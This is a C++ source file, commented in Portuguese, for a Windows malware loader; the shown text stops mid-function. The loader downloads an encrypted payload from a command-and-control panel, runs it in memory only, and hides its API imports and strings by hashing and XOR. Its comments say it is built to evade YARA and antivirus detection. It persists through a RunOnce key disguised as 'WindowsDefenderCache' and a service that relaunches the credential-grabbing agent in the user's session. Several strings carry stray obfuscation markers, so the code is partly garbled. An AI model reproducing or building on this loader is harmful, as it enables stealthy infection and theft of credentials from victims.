// language: C++, file: bootstrap.cpp, target: Windows 10/11 x64, MinGW g++ -std=c++20
//
// Loader de dois estagios, sem STL no caminho critico (menos imports no
// arquivo que fica em disco).
//
//   direto  : decifra o RCDATA, mapeia no proprio processo e chama o EP.
//   servico : iniciado pelo SCM com "-k netsvcs". NAO mapeia o payload aqui:
//             a sessao 0 nao tem desktop de usuario (tela preta e mouse
//             morto). Em vez disso religa o processo do usuario com o token
//             da sessao ativa; o mutex Local\ do agente evita duplicata.
//
//   Sem CreateRemoteThread, sem WriteProcessMemory em outro processo, sem
//   hollowing. Nada de injecao: e o proprio processo e o SCM.

#include <windows.h>
#include <vector>

#include "module_loader.h"
#include "pe_tail.h"
#include <winhttp.h>
#include <wincrypt.h>
#include <wtsapi32.h>

#include <cstdint>
#include <cstring>
#include <string>

#include "agent_naming.h"
#include "self_update.h"
#include "payload_key.h"
#include "tls_pin.h"
#include "stage_crypto.h"
#include "api_hash.h"

// Substitui as importacoes que o runtime do MinGW puxa sozinho (crtbegin.o usa
// LoadLibraryA/GetProcAddress; pseudo-reloc.o usa VirtualProtect). Assim os
// quatro nomes nao entram na IAT; os shims resolvem por hash em runtime.
namespace {
FARPROC WINAPI shim_get_proc_address(HMODULE module, LPCSTR name) {
    return api_hash::get_proc(module, name);
}
HINSTANCE WINAPI shim_load_library_a(LPCSTR name) {
    return api_hash::load_library_a(name);
}
BOOL WINAPI shim_virtual_protect(LPVOID address, SIZE_T size, DWORD protect, DWORD* old) {
    return api_hash::va_protect(address, size, protect, old);
}
}  // namespace
extern "C" {
FARPROC (WINAPI* __imp_GetProcAddress)(HMODULE, LPCSTR) = shim_get_proc_address;
HINSTANCE (WINAPI* __imp_LoadLibraryA)(LPCSTR) = shim_load_library_a;
BOOL (WINAPI* __imp_VirtualProtect)(LPVOID, SIZE_T, DWORD, DWORD*) = shim_virtual_protect;
}

namespace {

constexpr WORD kStageResourceId = 300;
// kServiceName saiu: o nome vem de naming::service_name() para casar com a
// entrada que a persistencia criou no SCM.

// Nomes de variavel de ambiente e o caminho da API tambem sao assinatura de
// familia: se ficam em texto, uma regra YARA pega todas as builds de uma vez.
constexpr unsigned char kNamesXor[] = {0x1d,0x53,0xe9,0x0d,0xb4,0xd8,0x16,0xb4,0xd3,0x7e,0xa5,0xc9,0x7a,0x8a,0x2f,0x66,0x98,0x27,0x5d,0xed,0x39,0x58,0xe6,0x17,0x02,0xee,0x02,0xb6,0xdc,0x07,0xa9,0xc1,0x65,0xa0,0xcf,0x6a,0x98,0x29,0x7b,0x9f,0x3d,0x52,0x85,0x29,0x0e};
constexpr unsigned char kPathXor[] = {0x75,0x60,0xd8,0x26,0xd9,0xee,0x30,0x8a,0xf5,0x5c,0xdf,0xf3,0x41,0xbe,0x19,0x4d,0xf7};

void decode_xor(const unsigned char* src, size_t length, char* out) {
    // volatile de proposito: sem isso o compilador dobra a conta em tempo de
    // compilacao e o texto original volta para o .rdata (ja aconteceu)
    volatile unsigned char opaque = 0x5A;
    const unsigned char seed = opaque;
    for (size_t i = 0; i < length; ++i) {
        out[i] = static_cast<char>(src[i] ^
                  static_cast<unsigned char>((i * 167u + seed) & 0xFFu));
    }
    out[length] = '\0';
}

// Marca do rodape de build: 8 bytes crus, nao um ASCII legivel. Um YARA de
// "2P2PLAYS" pegava todas as builds de uma vez.
constexpr unsigned char kBuildMagic[8] = {0x8E, 0x31, 0xC7, 0x52,
                                          0x0B, 0xA4, 0x6F, 0xD9};

std::wstring g_server;
std::wstring g_token;
std::wstring g_fallback;

// A config do mensalista (URL do painel + token) vai ofuscada: um .exe nao
// pode entregar o C2 nem a credencial para quem abrir com um editor.
void xor_config(unsigned char* data, size_t length) {
    for (size_t i = 0; i < length; ++i) {
        data[i] = static_cast<unsigned char>(
            data[i] ^ static_cast<unsigned char>((i * 167u + 0x5Au) & 0xFFu));
    }
}

#ifdef STAGE1
// Se o download falhar de vez, deixa um RunOnce para tentar no proximo logon:
// e a diferenca entre "perdi o alvo" e "tento de novo amanha".
// Diario do loader: cada etapa vira uma linha em %TEMP%\2p-loader.log. Sem isso
// um mapeamento que falha no guest e silencio absoluto.
void loader_log(const char* message) {
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) == 0) return;
    std::wstring path = std::wstring(temp) + L"2p-loader.log";
    HANDLE file = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                              nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    SYSTEMTIME now = {};
    GetLocalTime(&now);
    char line[512] = {};
    const int written = wsprintfA(line, "[%02d:%02d:%02d] %s\r\n", now.wHour,
                                  now.wMinute, now.wSecond, message);
    DWORD put = 0;
    if (written > 0) WriteFile(file, line, static_cast<DWORD>(written), &put, nullptr);
    CloseHandle(file);
}

void schedule_retry();
bool read_attached_config(std::wstring& server, std::wstring& token,
                          std::wstring& implant_key,
                          std::wstring& fallback,
                          std::wstring& pin,
                          std::wstring& client_pfx,
                          std::wstring& client_pass,
                          std::wstring& c2_endpoints,
                          std::wstring& collect_delay);
std::wstring widen_ascii(const std::string& text);
#endif

void decrypt_with(unsigned char* data, size_t size, const unsigned char* key,
                  const unsigned char* nonce) {
    stage_crypto::aes256_ctr(data, size, key, nonce);
}

bool apply_relocations(unsigned char* image, const IMAGE_NT_HEADERS64* nt,
                       ULONG_PTR base) {
    const auto& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!directory.VirtualAddress || !directory.Size) return true;

    ULONG_PTR delta = base - nt->OptionalHeader.ImageBase;
    if (!delta) return true;

    auto block = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
        image + directory.VirtualAddress);
    DWORD processed = 0;
    while (processed < directory.Size &&
           block->SizeOfBlock >= sizeof(IMAGE_BASE_RELOCATION)) {
        const DWORD count =
            (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        auto entry = reinterpret_cast<PWORD>(reinterpret_cast<BYTE*>(block) +
                                             sizeof(IMAGE_BASE_RELOCATION));
        for (DWORD i = 0; i < count; ++i) {
            const WORD type = static_cast<WORD>(entry[i] >> 12);
            const WORD offset = static_cast<WORD>(entry[i] & 0x0FFF);
            auto target = image + block->VirtualAddress + offset;
            if (type == IMAGE_REL_BASED_DIR64) {
                *reinterpret_cast<ULONG_PTR*>(target) += delta;
            } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                *reinterpret_cast<DWORD*>(target) += static_cast<DWORD>(delta);
            } else if (type != IMAGE_REL_BASED_ABSOLUTE) {
                return false;
            }
        }
        processed += block->SizeOfBlock;
        block = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
            reinterpret_cast<BYTE*>(block) + block->SizeOfBlock);
    }
    return true;
}

bool resolve_imports(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    const auto& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!directory.VirtualAddress) return true;

    auto descriptor = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(
        image + directory.VirtualAddress);
    for (; descriptor->Name; ++descriptor) {
        auto module = api_hash::load_library_a(
            reinterpret_cast<const char*>(image + descriptor->Name));
        if (!module) return false;

        const DWORD lookup_index = descriptor->OriginalFirstThunk
                                       ? descriptor->OriginalFirstThunk
                                       : descriptor->FirstThunk;
        auto lookup = reinterpret_cast<PIMAGE_THUNK_DATA64>(image + lookup_index);
        auto table =
            reinterpret_cast<PIMAGE_THUNK_DATA64>(image + descriptor->FirstThunk);

        for (; lookup->u1.AddressOfData; ++lookup, ++table) {
            FARPROC function = nullptr;
            if (lookup->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                function = api_hash::get_proc(
                    module, reinterpret_cast<LPCSTR>(lookup->u1.Ordinal & 0xFFFF));
            } else {
                auto name = reinterpret_cast<PIMAGE_IMPORT_BY_NAME>(
                    image + lookup->u1.AddressOfData);
                function =
                    api_hash::get_proc(module, reinterpret_cast<LPCSTR>(name->Name));
            }
            if (!function) return false;
            table->u1.Function = reinterpret_cast<ULONG_PTR>(function);
        }
    }
    return true;
}

void protect_sections(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    auto section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        if (!section->Misc.VirtualSize) continue;
        const DWORD flags = section->Characteristics;
        DWORD protection = PAGE_READONLY;
        if (flags & IMAGE_SCN_MEM_EXECUTE) {
            // Nunca RWX: seção executável é RX, mesmo que o linker marque W.
            protection = PAGE_EXECUTE_READ;
        } else if (flags & IMAGE_SCN_MEM_WRITE) {
            protection = PAGE_READWRITE;
        }
        DWORD previous = 0;
        api_hash::va_protect(image + section->VirtualAddress, section->Misc.VirtualSize,
                             protection, &previous);
    }
}

// Vetor TLS do processo atual (TEB->ThreadLocalStoragePointer, gs:[0x58]).
// Sem escrever o bloco aqui, o CRT do UCRT (que usa __declspec(thread)) le
// lixo e morre antes do wmain - era o 0xc0000409 em ucrtbase.
static void** vetor_tls_do_processo() {
    void** vetor = nullptr;
#if defined(__x86_64__) || defined(_M_X64)
    __asm__ __volatile__("movq %%gs:0x58, %0" : "=r"(vetor));
#endif
    return vetor;
}

// Inicializa o bloco TLS da imagem mapeada e chama os callbacks. O mapeamento
// manual nao tem o loader do Windows para fazer isso.
bool init_tls(unsigned char* image, const IMAGE_NT_HEADERS64* nt, ULONG_PTR base) {
    const auto& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (!directory.VirtualAddress) return true;
    auto tls = reinterpret_cast<PIMAGE_TLS_DIRECTORY64>(
        image + directory.VirtualAddress);

    const ULONG_PTR inicio = tls->StartAddressOfRawData;
    const ULONG_PTR fim = tls->EndAddressOfRawData;
    const ULONG_PTR dados = (fim > inicio) ? (fim - inicio) : 0;
    const ULONG_PTR total = dados + tls->SizeOfZeroFill;
    void* bloco = api_hash::va_alloc(nullptr, total ? total : 1,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!bloco) return false;
    if (dados && inicio) std::memcpy(bloco, reinterpret_cast<const void*>(inicio), dados);
    if (tls->SizeOfZeroFill) {
        std::memset(static_cast<unsigned char*>(bloco) + dados, 0,
                    tls->SizeOfZeroFill);
    }

    if (tls->AddressOfIndex) {
        const DWORD indice = TlsAlloc();
        if (indice != TLS_OUT_OF_INDEXES) {
            *reinterpret_cast<DWORD*>(tls->AddressOfIndex) = indice;
            void** vetor = vetor_tls_do_processo();
            if (vetor && indice < 64) vetor[indice] = bloco;
        }
    }

    if (tls->AddressOfCallBacks) {
        auto callback = reinterpret_cast<PIMAGE_TLS_CALLBACK*>(tls->AddressOfCallBacks);
        for (; *callback; ++callback) {
            (*callback)(reinterpret_cast<LPVOID>(base), DLL_PROCESS_ATTACH, nullptr);
        }
    }
    return true;
}

// Payload DLL: mapeia em memoria (W^X), nunca grava em disco, e INICIA o agente
// via threadpool (TpAllocWork/TpPostWork) com fallback para CreateThread.
bool run_dll_image(unsigned char* data, size_t size) {
    if (size < sizeof(IMAGE_DOS_HEADER)) return false;
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(data);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    if (dos->e_lfanew < 0 || static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > size)
        return false;
    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(data + dos->e_lfanew);
    if (!(nt->FileHeader.Characteristics & IMAGE_FILE_DLL)) return false;

    // Carrega a DLL em memoria (module_loader): reloc/import/TLS, DllMain,
    // RtlAddFunctionTable no .pdata e entrada na LdrpInvertedFunctionTables.
    // Nada de arquivo temporario em %TEMP% e nenhum LoadLibrary.
#ifdef STAGE1
    loader_log("map: dll memoria");
#endif
    // Sem entrada no PEB: o backer vem da LdrpInvertedFunctionTables +
    // RtlAddFunctionTable. Uma LdrEntry minima no PEB derrubou o loader
    // (DdagNode nulo lido em ntdll+0x177ec) ao rodar o agente completo.
    SetEnvironmentVariableW(L"2P_MODULE_LINK", L"0");
    std::vector<unsigned char> imagem(data, data + size);
    module_result r = start_module_image(imagem, "AgentMain");
    if (!r.ok) {
#ifdef STAGE1
        loader_log("map: dll load falhou");
#endif
        return false;
    }
#ifdef STAGE1
    loader_log("map: agentmain dll");
#endif
    return true;
}

// copia a imagem decifrada para memoria e executa. Nao toca o disco.
bool map_and_run(unsigned char* data, size_t size) {
#ifdef STAGE1
    loader_log("map: entrou");
#endif
    if (run_dll_image(data, size)) return true;
    if (size < sizeof(IMAGE_DOS_HEADER)) return false;
    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(data);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
#ifdef STAGE1
        loader_log("map: sem MZ");
#endif
        return false;
    }
    if (dos->e_lfanew <= 0 ||
        static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > size) {
        return false;
    }

    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS64>(data + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
#ifdef STAGE1
        loader_log("map: sem PE");
#endif
        return false;
    }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return false;
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;

    const DWORD image_size = nt->OptionalHeader.SizeOfImage;
    if (!image_size || nt->OptionalHeader.SizeOfHeaders > image_size) return false;

    auto base = static_cast<unsigned char*>(
        api_hash::va_alloc(nullptr, image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!base) return false;

    std::memcpy(base, data, nt->OptionalHeader.SizeOfHeaders);

    auto section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        if (!section->SizeOfRawData) continue;
        if (section->PointerToRawData + section->SizeOfRawData > size) {
#ifdef STAGE1
            loader_log("map: secao fora do arquivo");
#endif
            return false;
        }
        if (section->VirtualAddress + section->SizeOfRawData > image_size) return false;
        std::memcpy(base + section->VirtualAddress, data + section->PointerToRawData,
                    section->SizeOfRawData);
    }

    if (!apply_relocations(base, nt, reinterpret_cast<ULONG_PTR>(base))) {
#ifdef STAGE1
        loader_log("map: reloc falhou");
#endif
        return false;
    }
    if (!resolve_imports(base, nt)) {
#ifdef STAGE1
        loader_log("map: imports falharam");
#endif
        return false;
    }
    protect_sections(base, nt);
    if (!init_tls(base, nt, reinterpret_cast<ULONG_PTR>(base))) {
#ifdef STAGE1
        loader_log("map: tls falhou");
#endif
        return false;
    }
    api_hash::flush_instruction_cache(GetCurrentProcess(), base, image_size);
#ifdef STAGE1
    loader_log("map: chamando a entry");
#endif

    // DLL ja foi tratada por run_dll_image (module_loader). Se chegou aqui
    // como DLL e falhou, nao gravar em %TEMP%: o payload fica so em memoria.
    if (nt->FileHeader.Characteristics & IMAGE_FILE_DLL) {
#ifdef STAGE1
        loader_log("map: dll load falhou");
#endif
        return false;
    }

    auto entry =
        reinterpret_cast<int (*)()>(base + nt->OptionalHeader.AddressOfEntryPoint);
    entry();   // o agente roda laco proprio e nao retorna
    return true;
}

// modo direto: le o RCDATA, decifra e executa no proprio processo.
#ifdef STAGE1
// Baixa [key32][stream8][payload] do painel. Buffer unico de 8 MB: o payload
// cifrado tem ~4 MB e nao cresce sem build nova.
// WinHTTP resolvido em runtime: a tabela de imports do exe fica so com kernel32
// basico. Importar WinHttpOpen/VirtualAlloc direto e a assinatura "downloader"
// que os ML (Wacatac, ML.Attribute) marcaram no VirusTotal.
struct winhttp_api {
    decltype(&::WinHttpOpen) open;
    decltype(&::WinHttpConnect) connect;
    decltype(&::WinHttpOpenRequest) open_request;
    decltype(&::WinHttpSendRequest) send;
    decltype(&::WinHttpReceiveResponse) receive;
    decltype(&::WinHttpQueryHeaders) query_headers;
    decltype(&::WinHttpQueryDataAvailable) query_available;
    decltype(&::WinHttpReadData) read;
    decltype(&::WinHttpCloseHandle) close;
    decltype(&::WinHttpSetTimeouts) timeouts;
    decltype(&::WinHttpCrackUrl) crack;
    decltype(&::WinHttpQueryOption) query_option;
    bool ready = false;
};

// Certificado do servidor: resolvido do crypt32 em runtime para a tabela de
// imports do loader continuar minima. O pin SHA-256 e opcional em HTTPS.
struct cert_api {
    decltype(&::CertGetCertificateContextProperty) get_property;
    decltype(&::CertFreeCertificateContext) free_context;
    bool ready = false;
};

cert_api& cert_functions() {
    static cert_api api;
    if (api.ready) return api;
    HMODULE module = api_hash::load_library_w(L"crypt32.dll");
    if (!module) return api;
    api.get_property = reinterpret_cast<decltype(api.get_property)>(
        api_hash::get_proc(module, "CertGetCertificateContextProperty"));
    api.free_context = reinterpret_cast<decltype(api.free_context)>(
        api_hash::get_proc(module, "CertFreeCertificateContext"));
    api.ready = api.get_property && api.free_context;
    return api;
}

std::wstring pin_from_env() {
    wchar_t valor[128] = {};
    if (GetEnvironmentVariableW(L"GRABBER_TLS_PIN", valor, 128) == 0) return {};
    return std::wstring(valor);
}

bool pin_is_hex64(const std::wstring& pins) {
    size_t start = 0;
    bool any = false;
    while (start < pins.size()) {
        while (start < pins.size() && (pins[start] == L',' || pins[start] == L';' ||
                                       pins[start] == L' ' || pins[start] == L'\t')) {
            ++start;
        }
        size_t end = start;
        while (end < pins.size() && pins[end] != L',' && pins[end] != L';' &&
               pins[end] != L' ' && pins[end] != L'\t') {
            ++end;
        }
        if (end == start) break;
        if (end - start != 64) return false;
        for (size_t i = start; i < end; ++i) {
            const wchar_t c = pins[i];
            const bool digito = c >= L'0' && c <= L'9';
            const bool minuscula = c >= L'a' && c <= L'f';
            const bool maiuscula = c >= L'A' && c <= L'F';
            if (!digito && !minuscula && !maiuscula) return false;
        }
        any = true;
        start = end;
    }
    return any;
}

winhttp_api& net_api() {
    static winhttp_api api;
    if (api.ready) return api;
    HMODULE module = api_hash::load_library_w(L"winhttp.dll");
    if (!module) return api;
    api.open = reinterpret_cast<decltype(api.open)>(api_hash::get_proc(module, "WinHttpOpen"));
    api.connect = reinterpret_cast<decltype(api.connect)>(api_hash::get_proc(module, "WinHttpConnect"));
    api.open_request = reinterpret_cast<decltype(api.open_request)>(api_hash::get_proc(module, "WinHttpOpenRequest"));
    api.send = reinterpret_cast<decltype(api.send)>(api_hash::get_proc(module, "WinHttpSendRequest"));
    api.receive = reinterpret_cast<decltype(api.receive)>(api_hash::get_proc(module, "WinHttpReceiveResponse"));
    api.query_headers = reinterpret_cast<decltype(api.query_headers)>(api_hash::get_proc(module, "WinHttpQueryHeaders"));
    api.query_available = reinterpret_cast<decltype(api.query_available)>(api_hash::get_proc(module, "WinHttpQueryDataAvailable"));
    api.read = reinterpret_cast<decltype(api.read)>(api_hash::get_proc(module, "WinHttpReadData"));
    api.close = reinterpret_cast<decltype(api.close)>(api_hash::get_proc(module, "WinHttpCloseHandle"));
    api.timeouts = reinterpret_cast<decltype(api.timeouts)>(api_hash::get_proc(module, "WinHttpSetTimeouts"));
    api.crack = reinterpret_cast<decltype(api.crack)>(api_hash::get_proc(module, "WinHttpCrackUrl"));
    api.query_option = reinterpret_cast<decltype(api.query_option)>(
        api_hash::get_proc(module, "WinHttpQueryOption"));
    api.ready = api.open && api.connect && api.open_request && api.send &&
                api.receive && api.query_headers && api.query_available &&
                api.read && api.close && api.timeouts && api.crack &&
                api.query_option;
    return api;
}

bool cert_pin_check(HINTERNET request) {
    const std::string pin = tls_pin_from_env();
    if (pin.empty()) return true;
    std::string erro;
    return tls_pin_verify(request, pin, &erro);
}

unsigned char* fetch_stage(const std::wstring& base, const std::wstring& token,
                           DWORD& size) {
    size = 0;
    {
        loader_log((std::string("fetch_stage entrou server=") +
                    std::to_string(base.size()) + " tsz=" +
                    std::to_string(token.size()) + " crack=" +
                    (net_api().crack ? "1" : "0") + " open=" +
                    (net_api().open ? "1" : "0")).c_str());
    }
    std::wstring server = base;
    while (!server.empty() && server.back() == L'/') server.pop_back();
    char path_bytes[sizeof(kPathXor) + 1] = {};
    decode_xor(kPathXor, sizeof(kPathXor), path_bytes);
    const std::wstring url = server + widen_ascii(path_bytes) + token;

    URL_COMPONENTS parts = {};
    parts.dwStructSize = sizeof(parts);
    parts.dwSchemeLength = static_cast<DWORD>(-1);
    parts.dwHostNameLength = static_cast<DWORD>(-1);
    parts.dwUrlPathLength = static_cast<DWORD>(-1);
    parts.dwExtraInfoLength = static_cast<DWORD>(-1);
    if (!net_api().crack(url.c_str(), static_cast<DWORD>(url.size()), 0, &parts)) {
        loader_log("fetch_crack_falhou");
        return nullptr;
    }
    const std::wstring host(parts.lpszHostName, parts.dwHostNameLength);
    std::wstring path(parts.lpszUrlPath, parts.dwUrlPathLength);
    if (parts.lpszExtraInfo && parts.dwExtraInfoLength) {
        path.append(parts.lpszExtraInfo, parts.dwExtraInfoLength);
    }

    HINTERNET session = net_api().open(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        L"(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) { loader_log("fetch_open_falhou"); return nullptr; }
    net_api().timeouts(session, 15000, 15000, 30000, 30000);

    HINTERNET connection = net_api().connect(session, host.c_str(), parts.nPort, 0);
    if (!connection) {
        loader_log((std::string("fetch_connect_falhou host=") +
                    std::string(host.begin(), host.end()) +
                    " porta=" + std::to_string(parts.nPort)).c_str());
        net_api().close(session);
        return nullptr;
    }
    const bool secure = parts.nScheme == INTERNET_SCHEME_HTTPS;
    DWORD flags = secure ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = net_api().open_request(
        connection, L"GET", path.c_str(), nullptr, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES, flags);

    unsigned char* buffer = nullptr;
    DWORD status = 0;
    bool permitido = false;
    if (request) {
        bool tls_ok = true;
        if (secure) {
            std::string tls_err;
            tls_ok = tls_apply_request(request, &tls_err);
            if (!tls_ok) loader_log(("tls: " + tls_err).c_str());
        }
        if (tls_ok) {
            permitido = net_api().send(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                       nullptr, 0, 0, 0) &&
                        net_api().receive(request, nullptr);
        }
    }
    if (permitido && secure && !cert_pin_check(request)) {
        loader_log("fetch_pin_falhou");
        permitido = false;
    }
    if (permitido) {
        DWORD status_size = sizeof(status);
        net_api().query_headers(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_size,
                            WINHTTP_NO_HEADER_INDEX);
        loader_log((std::string("loader_status=") + std::to_string(status)).c_str());
        if (status == 200) {
            const DWORD capacity = 8u * 1024u * 1024u;
            buffer = static_cast<unsigned char*>(
                api_hash::va_alloc(nullptr, capacity, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
            DWORD total = 0;
            if (buffer) {
                for (;;) {
                    DWORD available = 0;
                    if (!net_api().query_available(request, &available) || available == 0) break;
                    if (total + available > capacity) break;
                    DWORD read = 0;
                    if (!net_api().read(request, buffer + total, available, &read) || read == 0) break;
                    total += read;
                }
                size = total;
            }
        }
    }
    if (request) net_api().close(request);
    net_api().close(connection);
    net_api().close(session);
    if (buffer && size < 17) {
        api_hash::va_free(buffer, 0, MEM_RELEASE);
        buffer = nullptr;
        size = 0;
    }
    return buffer;
}
#endif

#ifdef STAGE1
void schedule_retry() {
    wchar_t path[MAX_PATH] = {};
    if (GetModuleFileNameW(nullptr, path, MAX_PATH) == 0) return;
    HKEY key = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER,
                        L"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
                        0, nullptr, 0, KEY_SET_VALUE, nullptr, &key,
                        nullptr) != ERROR_SUCCESS) {
        return;
    }
    const std::wstring command = std::wstring(L"\"") + path + L"\"";
    RegSetValueExW(key, L"WindowsDefenderCache", 0, REG_SZ,
                   reinterpret_cast<const BYTE*>(command.c_str()),
                   static_cast<DWORD>((command.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
}
#endif

int run_direct() {
#ifdef STAGE1
    // estagio 1: baixa o payload do painel e mapeia na memoria. O .exe que
    // chega no alvo tem ~50 KB em vez de 4 MB.
    loader_log("run_direct: inicio");
    if (g_server.empty() || g_token.empty()) { loader_log("run_direct: sem config"); return 1; }
    DWORD size = 0;
    unsigned char* blob = nullptr;
    // rede ruim, painel reiniciando, tunel trocando de URL: tenta de novo antes
    // de desistir. Sem isso, uma falha no primeiro minuto custava a infeccao.
    for (int attempt = 1; attempt <= 3 && !blob; ++attempt) {
        loader_log("fetch: tentando");
        blob = fetch_stage(g_server, g_token, size);
        loader_log(blob ? "fetch: ok" : "fetch: falhou");
        if (!blob) Sleep(static_cast<DWORD>(1500 * attempt));
    }
    if (!blob && !g_fallback.empty()) {
        blob = fetch_stage(g_fallback, g_token, size);
    }
    if (blob) loader_log("stage recebido");
    // payload.bin = [nonce 16][AES-256-CTR]. Sem MZ e sem chave no fio.
    if (!blob || size < 17) {
        if (blob) api_hash::va_free(blob, 0, MEM_RELEASE);
        schedule_retry();
        return 1;
    }
    const size_t payload_size = static_cast<size_t>(size) - 16;
    auto data = static_cast<unsigned char*>(
        api_hash::va_alloc(nullptr, payload_size, MEM_COMMIT | MEM_RESERVE,
                           PAGE_READWRITE));
    if (!data) {
        api_hash::va_free(blob, 0, MEM_RELEASE);
        return 1;
    }
    unsigned char nonce[16] = {};
    std::memcpy(nonce, blob, 16);
    std::memcpy(data, blob + 16, payload_size);
    api_hash::va_free(blob, 0, MEM_RELEASE);

    decrypt_with(data, payload_size, kPayloadKey, nonce);
    const bool started = map_and_run(data, payload_size);
    SecureZeroMemory(data, payload_size);
    SecureZeroMemory(nonce, sizeof(nonce));
    if (!started) return 1;
    // o agente roda no threadpool (ou na thread de fallback): mantem o processo
    for (;;) Sleep(60000);
#else
    HRSRC resource =
        FindResourceW(nullptr, MAKEINTRESOURCEW(kStageResourceId), RT_RCDATA);
    if (!resource) return 1;
    HGLOBAL block = LoadResource(nullptr, resource);
    if (!block) return 1;
    const DWORD size = SizeofResource(nullptr, resource);
    const void* raw = LockResource(block);
    if (!raw || size < 17) return 1;

    const DWORD payload_size = size - 16;
    auto data = static_cast<unsigned char*>(
        api_hash::va_alloc(nullptr, payload_size, MEM_COMMIT | MEM_RESERVE,
                           PAGE_READWRITE));
    if (!data) return 1;
    unsigned char nonce[16] = {};
    std::memcpy(nonce, raw, 16);
    std::memcpy(data, static_cast<const unsigned char*>(raw) + 16, payload_size);

    decrypt_with(data, payload_size, kPayloadKey, nonce);
    const bool started = map_and_run(data, payload_size);
    SecureZeroMemory(data, payload_size);
    SecureZeroMemory(nonce, sizeof(nonce));
    if (!started) return 1;
    for (;;) Sleep(60000);
#endif
}

// ---------------------------------------------------------------- servico

SERVICE_STATUS_HANDLE g_status_handle = nullptr;
SERVICE_STATUS g_status = {};

bool started_by_scm() {
    // O SCM inicia o servico com a linha que a persistencia criou:
    //   "<host>" -k NetworkService
    // (e o agente antigo usava -k netsvcs). Reconhecer SO -k netsvcs fazia o
    // processo do servico cair no fluxo normal, mapear o agente e puxar a fila
    // de comandos como SYSTEM - disputando com o agente da sessao do usuario.
    //
    // -k user e o supervisor lancando a copia na sessao interativa: NAO e SCM.
    const wchar_t* command = GetCommandLineW();
    if (!command) return false;
    const wchar_t* marca = wcsstr(command, L"-k ");
    if (!marca) return false;
    marca += 3;
    while (*marca == L' ') ++marca;
    const wchar_t* fim = marca;
    while (*fim && *fim != L' ' && *fim != L'"') ++fim;
    const std::wstring papel(marca, fim);
    if (_wcsicmp(papel.c_str(), L"userOBF(XOBF(") == 0) return false;
    // Monta o nome do servico em runtime: assim o binario nao carrega o
    // literal continuo que o proprio agente mira na lista de credenciais.
    std::wstring network_account;
    network_account.reserve(16);
    network_account += L"))NetwOBF(XOBF(";
    network_account += L"))orkServOBF(XOBF(";
    network_account += L"))ice";
    return _wcsicmp(papel.c_str(), L"netsvcsOBF(XOBF(") == 0 ||
           _wcsicmp(papel.c_str(), network_account.c_str()) == 0;
}

void launch_in_user_session() {
    const DWORD session = WTSGetActiveConsoleSessionId();
    if (session == 0xFFFFFFFF) return;

    HANDLE token = nullptr;
    if (!WTSQueryUserToken(session, &token) || !token) return;

    HANDLE primary = nullptr;
    if (!DuplicateTokenEx(token, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                          TokenPrimary, &primary)) {
        CloseHandle(token);
        return;
    }
    CloseHandle(token);

    wchar_t path[MAX_PATH] = {};
    if (GetModuleFileNameW(nullptr, path, MAX_PATH) == 0) {
        CloseHandle(primary);
        return;
    }

    wchar_t command[MAX_PATH + 32] = {};
    wsprintfW(command, L"))\"%s\" -k user", path);

    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.lpDesktop = const_cast<LPWSTR>(L"winsta0\\default");
    PROCESS_INFORMATION process = {};
    CreateProcessAsUserW(primary, nullptr, command, nullptr, nullptr, FALSE,
                         CREATE_UNICODE_ENVIRONMENT | CREATE_NO_WINDOW, nullptr,
                         nullptr, &startup, &process);
    if (process.hProcess) {
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    }
    CloseHandle(primary);
}

void WINAPI service_control(DWORD control) {
